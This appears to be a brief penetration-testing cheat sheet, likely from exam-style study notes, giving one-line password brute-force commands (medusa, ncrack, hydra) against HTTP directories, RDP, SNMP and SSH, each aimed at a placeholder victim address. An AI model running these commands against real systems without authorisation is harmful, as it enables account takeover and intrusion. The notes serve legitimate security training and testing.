## Goals
* To use prepared password file and brute force network services such as HTTP, SSH, FTP...

## HTTP Brute force
Attack on htaccess protected web directory
* `medusa -h victim-ip -u admin -P password-file.txt -M http -m DIR:/admin -T 10`

## RDP Brute force
Attack on Windows RDP
* `ncrack -vv --user offsec -P password-file.txt rdp://victim-ip`

## SNMP Brute Force
Attack on SNMP. Can be use for other protocols
* `hydra -P password-file.txt -v victim-ip snmp`

## SSH Brute Force
Attack on SSH
* `hydra -l root -P password-file.txt victim-ip ssh`